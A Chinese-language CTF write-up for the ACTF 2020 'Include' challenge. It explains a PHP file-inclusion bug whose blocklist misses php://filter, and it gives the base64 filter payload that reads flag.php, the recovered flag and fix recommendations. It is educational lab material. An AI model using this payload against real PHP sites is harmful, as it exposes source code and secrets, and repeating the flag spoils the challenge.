# [ACTF 2020 新生赛] Include
## 一、题目概述

页面只有一个 `tips` 链接，点击后 URL 变为 `?file=flag.php`，属于典型的文件包含功能。**include经常和伪协议相关**。

## 二、漏洞原理

### 1. 文件包含漏洞成因

后端用 `include($file)` 把用户可控的 `file` 参数作为要包含的文件路径。当参数可被控制指向任意文件时，就可能包含远程/本地文件、执行脚本，或借助伪协议读取源码。

本题后端源码：

```php
<?php
error_reporting(0);
$file = $_GET["file"];
if(stristr($file,"php://input") || stristr($file,"zip://") || stristr($file,"phar://") || stristr($file,"data:")){
    exit('hacker!');
}
if($file){
    include($file);
} else {
    echo '<a href="?file=flag.php">tips</a>';
}
?>
```

过滤使用 `stristr`（不区分大小写）拦截四类伪协议，但 `php://filter` 不在拦截名单内。

### 2. 为什么直接包含看不到 flag

被包含的 `.php` 文件会被当作 PHP 脚本执行：可执行的代码部分运行后输出结果，**注释、变量定义等不会原样显示**。

### 3. `php://filter` 读源码原理

`php://filter` 是 PHP 内置流包装协议，可在数据流经过时套用过滤器处理文件内容。常用格式：

```text
php://filter/read=<过滤器>/resource=<目标文件>
```

本题使用的过滤器 `convert.base64-encode` 会把文件内容做 base64 编码后再输出。编码后的内容不再是可执行的 PHP 代码，因此会以纯文本形式回显在页面上；把这段 base64 复制到本地解码，即可还原完整源码（包括注释）。

其他常用过滤器：

| 过滤器 | 作用 |
|---|---|
| `convert.base64-encode` | 内容 base64 编码 |
| `convert.base64-decode` | 内容 base64 解码 |
| `string.toupper` | 转大写 |
| `string.tolower` | 转小写 |
| `string.strip_tags` | 去除 HTML/PHP 标签 |
|`convert.iconv.A.B`| 把文件内容从 A 编码，转成 B 编码|

## 三、复现步骤

### 1. 确认文件包含点

点击 `tips` 链接，URL 出现 `?file=flag.php`，页面回显 `Can you find out the flag?`，判断 `file` 参数被传入 `include()`。

### 2. 尝试直接包含

```text
?file=flag.php
```

页面只输出普通提示，注释中的 flag 未显示——源码被执行而非原样读取。

### 3. 用 php://filter 编码读源码

构造伪协议参数，把 `flag.php` 内容 base64 编码后输出：

```text
?file=php://filter/read=convert.base64-encode/resource=flag.php
```

页面返回一段 base64 字符串，例如：

```text
PD9waHAKZWNobyAiQ2FuIHlvdSBmaW5kIG91dCB0aGUgZmxhZz8iOyAvL2ZsYWd7YWJj...
```

### 4. 本地 base64 解码

将该字符串复制到 base64 解码工具（或本地命令）解码，还原源码：

```php
<?php
echo "Can you find out the flag?";
//CTF2{57a2271b-d78f-4658-9706-8d1f02f710ed}
```

flag 位于注释行中，解码后即可读取。

## 四、防御与总结

### 漏洞成因

- 包含路径由用户可控，未做白名单限制；
- 伪协议过滤只拦截了部分包装协议，`php://filter` 仍可用于读源码；
- 源码中敏感信息（flag）直接放在被包含文件里，可通过编码读取还原。

### 修复建议

1. **包含白名单**：`include` 的目标文件限定在固定目录和固定文件名内，禁止用户直接控制路径；
2. **禁用危险伪协议**：在 PHP 配置或代码层关闭不必要的流包装协议，限制 `allow_url_include`；
3. **敏感信息外置**：flag、密钥等不写入 Web 可包含的源码文件，放入配置文件或环境变量并做访问隔离；
4. **目录隔离**：上传/包含目录与脚本执行目录分离，限制相对路径遍历。

### 收获

- 文件包含题先看参数名（`file`、`page`、`path`、`template`）和 URL 中的文件名，判断是本地包含还是远程包含；
- 想读 PHP 源码却看不到内容时，优先用 `php://filter/convert.base64-encode` 编码输出再解码；
- 被过滤的伪协议要分清：`php://input`（读 POST 原始数据执行）、`data:`（内联数据）、`zip://`/`phar://`（压缩包/反序列化）、`php://filter`（流过滤器）各有用途；
- `stristr` 不区分大小写，绕过大小写变形通常无效。
